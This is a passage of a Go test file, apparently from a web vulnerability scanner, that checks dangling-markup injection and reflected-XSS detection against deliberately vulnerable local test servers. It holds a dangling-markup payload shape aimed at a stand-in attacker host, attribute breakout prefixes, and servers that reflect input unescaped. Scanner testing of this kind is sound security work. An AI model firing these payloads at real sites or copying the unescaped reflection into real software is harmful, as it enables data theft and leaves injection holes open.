// test's fakeDMConfirmer can read back exactly what a real browser
// navigation actually sent.
func newDanglingMarkupFixture(t *testing.T) (*httptest.Server, *string) {
	t.Helper()
	var mu sync.Mutex
	var lastQuery string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/search" {
			// A real browser also auto-requests /favicon.ico after
			// navigating -- ignored here so that unrelated, query-less
			// request can never clobber the one query string this
			// fixture actually exists to capture.
			mu.Lock()
			lastQuery = r.URL.RawQuery
			mu.Unlock()
		}
		q := r.URL.Query().Get("q")
		fmt.Fprintf(w, `<html><body><p>No results found for: %s</p></body></html>`, q)
	}))
	return srv, &lastQuery
}

func TestTestDanglingMarkup_NilConfirmer_NoBehaviorChange(t *testing.T) {
	srv, _ := newDanglingMarkupFixture(t)
	defer srv.Close()
	verifier := verifierOrSkip(t)
	client := newClient(context.Background())

	if f := testDanglingMarkup(context.Background(), client, srv.URL+"/search?q=hello", verifier, nil, nil, nil); f != nil {
		t.Errorf("expected nil confirmer to skip the check entirely, got %+v", f)
	}
}

func TestTestDanglingMarkup_NilVerifier_NoBehaviorChange(t *testing.T) {
	srv, _ := newDanglingMarkupFixture(t)
	defer srv.Close()
	client := newClient(context.Background())
	confirmer := &fakeDMConfirmer{confirmed: true}

	if f := testDanglingMarkup(context.Background(), client, srv.URL+"/search?q=hello", nil, confirmer, nil, nil); f != nil {
		t.Errorf("expected nil verifier to skip the check entirely, got %+v", f)
	}
	if confirmer.calls != 0 {
		t.Errorf("expected the confirmer to never be called with no verifier available, got %d calls", confirmer.calls)
	}
}

// TestTestDanglingMarkup_PreFilterSkipsEscapedReflection locks in the
// cheap static pre-filter: a page that HTML-escapes its reflection
// (the same defense that would defeat every OTHER technique in this
// package) must never even attempt the expensive real-browser+OOB
// path -- the confirmer must not be called at all.
func TestTestDanglingMarkup_PreFilterSkipsEscapedReflection(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("q")
		fmt.Fprintf(w, `<html><body><p>No results found for: %s</p></body></html>`, gohtml.EscapeString(q))
	}))
	defer srv.Close()
	verifier := verifierOrSkip(t)
	client := newClient(context.Background())
	confirmer := &fakeDMConfirmer{confirmed: true}

	if f := testDanglingMarkup(context.Background(), client, srv.URL+"/search?q=hello", verifier, confirmer, nil, nil); f != nil {
		t.Errorf("expected no finding against a page that HTML-escapes its reflection, got %+v", f)
	}
	if confirmer.calls != 0 {
		t.Errorf("expected the pre-filter to skip the real OOB attempt entirely for an escaped page, got %d calls", confirmer.calls)
	}
}

// TestTestDanglingMarkup_RealInteractionWithCanary_ReturnsExploitedFinding
// is the full positive case: a page that reflects its query parameter
// completely unescaped, a real browser navigation (via
// verifier.VisitForSideEffect) that genuinely reaches the target
// server carrying the real, randomly-generated canary in its query
// string, and a confirmer whose detail is built from that real,
// observed request -- proving the canary-matching logic accepts a
// genuinely-confirmed interaction.
func TestTestDanglingMarkup_RealInteractionWithCanary_ReturnsExploitedFinding(t *testing.T) {
	srv, lastQuery := newDanglingMarkupFixture(t)
	defer srv.Close()
	verifier := verifierOrSkip(t)
	client := newClient(context.Background())
	confirmer := &fakeDMConfirmer{confirmed: true, capturedQuery: lastQuery}

	findings := testDanglingMarkup(context.Background(), client, srv.URL+"/search?q=hello", verifier, confirmer, func(string) {}, nil)
	if len(findings) == 0 {
		t.Fatalf("expected a dangling-markup finding once a real OOB interaction carrying the canary is observed")
	}
	f := findings[0]
	if !f.Exploited {
		t.Error("expected Exploited=true -- a real observed OOB interaction carrying this scan's own canary is definitive proof")
	}
	if f.Severity != SeverityCritical {
		t.Errorf("severity = %q, want %q", f.Severity, SeverityCritical)
	}
	if !strings.Contains(f.Title, "query parameter q") {
		t.Errorf("expected the finding title to name the vulnerable parameter, got %q", f.Title)
	}
	if confirmer.calls != 1 {
		t.Errorf("expected the confirmer to be called exactly once, got %d", confirmer.calls)
	}
}

// TestTestDanglingMarkup_InteractionWithoutCanary_NoFinding locks in
// that a real interaction which doesn't carry THIS attempt's own
// canary (a coincidental unrelated Collaborator hit, or a captured
// path truncated before reaching it) is never mistaken for proof of
// this specific technique.
func TestTestDanglingMarkup_InteractionWithoutCanary_NoFinding(t *testing.T) {
	srv, _ := newDanglingMarkupFixture(t)
	defer srv.Close()
	verifier := verifierOrSkip(t)
	client := newClient(context.Background())
	confirmer := &fakeDMConfirmer{confirmed: true, detailOverride: "an unrelated real interaction with no canary at all"}

	if f := testDanglingMarkup(context.Background(), client, srv.URL+"/search?q=hello", verifier, confirmer, nil, nil); f != nil {
		t.Errorf("expected no finding when the observed interaction doesn't contain this attempt's own canary, got %+v", f)
	}
}

// TestTestDanglingMarkup_NoInteraction_NoFinding locks in that a
// negative real-OOB result produces no finding at all -- there is no
// honest weaker hedge to fall back to, exactly like ssrf's own
// testBlindOOB.
func TestTestDanglingMarkup_NoInteraction_NoFinding(t *testing.T) {
	srv, _ := newDanglingMarkupFixture(t)
	defer srv.Close()
	verifier := verifierOrSkip(t)
	client := newClient(context.Background())
	confirmer := &fakeDMConfirmer{confirmed: false}

	if f := testDanglingMarkup(context.Background(), client, srv.URL+"/search?q=hello", verifier, confirmer, nil, nil); f != nil {
		t.Errorf("expected no finding when the OOB provider observed no interaction, got %+v", f)
	}
}

// TestTestDanglingMarkup_ConfirmerUnreachable_NoFinding proves an OOB
// provider that's simply down never fabricates a finding.
func TestTestDanglingMarkup_ConfirmerUnreachable_NoFinding(t *testing.T) {
	srv, _ := newDanglingMarkupFixture(t)
	defer srv.Close()
	verifier := verifierOrSkip(t)
	client := newClient(context.Background())
	confirmer := &fakeDMConfirmer{err: errDMConfirmerUnreachable}

	if f := testDanglingMarkup(context.Background(), client, srv.URL+"/search?q=hello", verifier, confirmer, nil, nil); f != nil {
		t.Errorf("expected no finding when the OOB provider itself is unreachable, got %+v", f)
	}
}

var errDMConfirmerUnreachable = fmt.Errorf("burp mcp connection lost")

// TestTest_EndToEnd_DanglingMarkupConfirmedViaOOB exercises the full
// Test -> testDanglingMarkup path, not just the unit in isolation.
func TestTest_EndToEnd_DanglingMarkupConfirmedViaOOB(t *testing.T) {
	srv, lastQuery := newDanglingMarkupFixture(t)
	defer srv.Close()
	verifier := verifierOrSkip(t)
	confirmer := &fakeDMConfirmer{confirmed: true, capturedQuery: lastQuery}

	findings := Test(context.Background(), newClient(context.Background()), srv.URL+"/search?q=hello", "", verifier, confirmer, func(string) {}, nil)
	var found bool
	for _, f := range findings {
		if strings.Contains(f.Title, "Dangling markup injection confirmed") {
			found = true
			if !f.Exploited {
				t.Error("expected the end-to-end dangling-markup finding to be Exploited=true")
			}
		}
	}
	if !found {
		t.Errorf("expected a dangling-markup finding via the real OOB confirmer, got %+v", findings)
	}
}

// newAttributeContextDanglingMarkupFixture serves a page at /search
// whose reflection point sits INSIDE an already-open, quoted HTML
// attribute (value="...") rather than standalone tag/text context, with
// a naive escaper that only escapes a LEADING "<" character (a common,
// incomplete "don't let user input open a tag" defense) -- a breakout
// prefix's own leading quote isn't itself dangerous-looking to this
// filter, so it survives completely untouched, and the tag-opening "<"
// that follows it (no longer the FIRST character of the submitted
// value) sails through unescaped too. The bare, no-breakout-prefix
// shape's own leading "<" gets escaped and can never survive here at
// all -- exactly the real PortSwigger "dangling markup" scenario this
// fix's own breakout-prefix variants exist for: without a leading `">`/
// `'>` to first close the attribute (and the enclosing tag), the
// unterminated <img> tag can never be created as real, standalone
// markup in the first place.
func newAttributeContextDanglingMarkupFixture(t *testing.T) (*httptest.Server, *string) {
	t.Helper()
	var mu sync.Mutex
	var lastQuery string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/search" {
			mu.Lock()
			lastQuery = r.URL.RawQuery
			mu.Unlock()
		}
		q := r.URL.Query().Get("q")
		escaped := q
		if strings.HasPrefix(escaped, "<") {
			escaped = "&lt;" + escaped[1:]
		}
		fmt.Fprintf(w, `<html><body><input type="hidden" name="search" value="%s"></body></html>`, escaped)
	}))
	return srv, &lastQuery
}

// TestTestDanglingMarkup_AttributeContextRequiresBreakoutPrefix is the
// fix-#5 regression test: testDanglingMarkup previously only ever tried
// the bare, no-breakout-prefix payload shape, which this fixture's own
// leading-"<"-escaping defeats completely (its pre-filter never
// passes) -- so, before this fix, this parameter was skipped entirely
// with no finding at all, even though it's genuinely vulnerable via the
// classic PortSwigger dangling-markup breakout. The `">`-prefixed
// variant's own pre-filter DOES pass (its first character is a quote,
// not "<", so the escaper leaves it untouched), letting the real OOB
// attempt proceed and confirm.
func TestTestDanglingMarkup_AttributeContextRequiresBreakoutPrefix(t *testing.T) {
	srv, lastQuery := newAttributeContextDanglingMarkupFixture(t)
	defer srv.Close()
	verifier := verifierOrSkip(t)
	client := newClient(context.Background())
	confirmer := &fakeDMConfirmer{confirmed: true, capturedQuery: lastQuery}

	findings := testDanglingMarkup(context.Background(), client, srv.URL+"/search?q=hello", verifier, confirmer, nil, nil)
	if len(findings) == 0 {
		t.Fatalf("expected a dangling-markup finding via the breakout-prefix variant against an attribute-context reflection, got none")
	}
	f := findings[0]
	if !f.Exploited {
		t.Error("expected Exploited=true -- a real observed OOB interaction carrying this scan's own canary is definitive proof")
	}
	if !strings.Contains(f.Description, `q="><img src="http://<attacker-controlled-host>`) {
		t.Errorf("expected the winning variant to be the double-quote breakout-prefixed shape, got description: %s", f.Description)
	}
}

// TestTestDanglingMarkup_AttributeContextBareVariantAlonePreFilterFails
// isolates the exact mechanism the fix above depends on: the bare, no-
// prefix shape's pre-filter must fail against this fixture (proving the
// coverage gap this fix closes was real), while a genuinely unrelated,
// non-vulnerable target still produces nothing at all regardless of
// prefix. Exercised indirectly through the confirmer's own call count:
// if the bare variant's pre-filter incorrectly passed, the confirmer
// would be invoked (and satisfied) on the FIRST variant tried, without
// ever needing to reach the breakout-prefixed ones -- this doesn't
// distinguish that case from the fix working correctly on its own, so
// this test instead directly re-uses the SAME plain-HTTP pre-filter
// logic the real function runs, confirming the bare shape's own request
// really does come back escaped here.
func TestTestDanglingMarkup_AttributeContextBareVariantAlonePreFilterFails(t *testing.T) {
	srv, _ := newAttributeContextDanglingMarkupFixture(t)
	defer srv.Close()
	client := newClient(context.Background())

	bareMarker := "bbtooldmcheck"
	barePayload := danglingMarkupProbeShape(bareMarker)
	body, _, _, err := fetch(context.Background(), client, http.MethodGet, srv.URL+"/search?q="+url.QueryEscape(barePayload), nil, "")
	if err != nil {
		t.Fatalf("fetch failed: %v", err)
	}
	if strings.Contains(body, barePayload) {
		t.Fatal("test setup error: expected the fixture to escape the bare, no-breakout-prefix shape's own leading '<'")
	}

	breakoutPayload := `">` + danglingMarkupProbeShape(bareMarker)
	body, _, _, err = fetch(context.Background(), client, http.MethodGet, srv.URL+"/search?q="+url.QueryEscape(breakoutPayload), nil, "")
	if err != nil {
		t.Fatalf("fetch failed: %v", err)
	}
	if !strings.Contains(body, breakoutPayload) {
		t.Fatal("test setup error: expected the fixture to reflect the breakout-prefixed shape completely unescaped")
	}
}

// TestTestDanglingMarkup_BoundsRealOOBAttemptsAcrossParamsAndPrefixes locks
// in maxDanglingMarkupOOBAttempts: a page reflecting MULTIPLE query
// parameters completely unescaped (so the cheap pre-filter passes for
// every one of them, across all 3 breakout-prefix variants each) must
// still never make more than maxDanglingMarkupOOBAttempts real,
// expensive confirmer.Confirm calls -- unbounded, a real OOB provider's
// own 45s-per-attempt wait (BurpOOBConfirmer.DefaultCollaboratorWait)
// could stall a single page for several minutes.
func TestTestDanglingMarkup_BoundsRealOOBAttemptsAcrossParamsAndPrefixes(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprintf(w, `<html><body><p>%s %s %s %s</p></body></html>`,
			r.URL.Query().Get("a"), r.URL.Query().Get("b"), r.URL.Query().Get("c"), r.URL.Query().Get("d"))
	}))
	defer srv.Close()
	verifier := verifierOrSkip(t)
	client := newClient(context.Background())
	// confirmed:false so the loop never short-circuits on an early
	// success -- this isolates the attempt-count cap itself.
	confirmer := &fakeDMConfirmer{confirmed: false}

	testDanglingMarkup(context.Background(), client, srv.URL+"/search?a=1&b=2&c=3&d=4", verifier, confirmer, nil, nil)

	if confirmer.calls > maxDanglingMarkupOOBAttempts {
		t.Errorf("expected at most %d real OOB attempts across every param/prefix combination, got %d", maxDanglingMarkupOOBAttempts, confirmer.calls)
	}
	if confirmer.calls == 0 {
		t.Error("expected at least one real OOB attempt against a page that reflects every param unescaped -- the cap shouldn't suppress every attempt")
	}
}

// newFakeVulnerableJSONPUTServer echoes a JSON PUT/PATCH request
// body's "comment" field back unescaped in an HTML-typed response --
// the same bug shape newFakeVulnerableServer's "/comment" form-field
// case tests, but reached only via a raw JSON body, the shape a real
// PUT/PATCH REST endpoint (documented via apischema.Endpoint) uses and
// an HTML-form-based Test() call can never see at all.
func newFakeVulnerableJSONPUTServer(t *testing.T) *httptest.Server {
	t.Helper()
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPut {
			http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
			return
		}
		var body map[string]string
		if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
			http.Error(w, "bad json", http.StatusBadRequest)
			return
		}
		fmt.Fprintf(w, `<html><body>Comment: %s</body></html>`, body["comment"])
	}))
}

func TestTestAPIEndpoint_ConfirmsReflectedXSSViaJSONBodyField(t *testing.T) {
	srv := newFakeVulnerableJSONPUTServer(t)
	defer srv.Close()

	ep := apischema.Endpoint{Path: "/comments/{id}", Method: "PUT", BodyFields: []string{"comment"}}
	findings := TestAPIEndpoint(context.Background(), newClient(context.Background()), srv.URL, ep, func(string) {})
	if len(findings) == 0 {
		t.Fatal("expected a reflected-XSS finding, got none")
	}
	f := findings[0]
	// No real browser ever navigates to a raw JSON API response, so
	// this can never be headless-execution-confirmed -- see
	// TestAPIEndpoint's own doc comment.
	if f.Exploited {
		t.Error("expected Exploited=false -- API JSON body findings are never headless-execution-confirmed")
	}
	if f.Severity != SeverityMedium {
		t.Errorf("severity = %q, want %q for an unconfirmed heuristic match", f.Severity, SeverityMedium)
	}
	if !strings.Contains(f.Title, "JSON body comment") {
		t.Errorf("expected title to name the vulnerable body field, got: %s", f.Title)
	}
	if !strings.Contains(f.RawRequest, "PUT") {
		t.Errorf("expected the raw request to be a PUT, got: %q", f.RawRequest)
	}
}

func TestTestAPIEndpoint_GETMethodEndpointSkipped(t *testing.T) {
	srv := newFakeVulnerableServer(t)
	defer srv.Close()

	ep := apischema.Endpoint{Path: "/search", Method: "GET", Params: []apischema.Param{{Name: "q", In: "query"}}}
	findings := TestAPIEndpoint(context.Background(), newClient(context.Background()), srv.URL, ep, func(string) {})
	if len(findings) != 0 {
		t.Errorf("expected GET-method endpoints to be skipped (already covered by Test via apischema.FuzzableURLs), got %+v", findings)
	}
}

func TestTestAPIEndpoint_SafeJSONBodyFieldProducesNoFindings(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body map[string]string
		if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
			http.Error(w, "bad json", http.StatusBadRequest)
			return
		}
		fmt.Fprintf(w, `<html><body>Comment: %s</body></html>`, htmlEscape(body["comment"]))
	}))
	defer srv.Close()

	ep := apischema.Endpoint{Path: "/comments/{id}", Method: "PATCH", BodyFields: []string{"comment"}}
	findings := TestAPIEndpoint(context.Background(), newClient(context.Background()), srv.URL, ep, func(string) {})
	if len(findings) != 0 {
		t.Errorf("expected no findings against a properly HTML-escaping JSON body endpoint, got %+v", findings)
	}
}
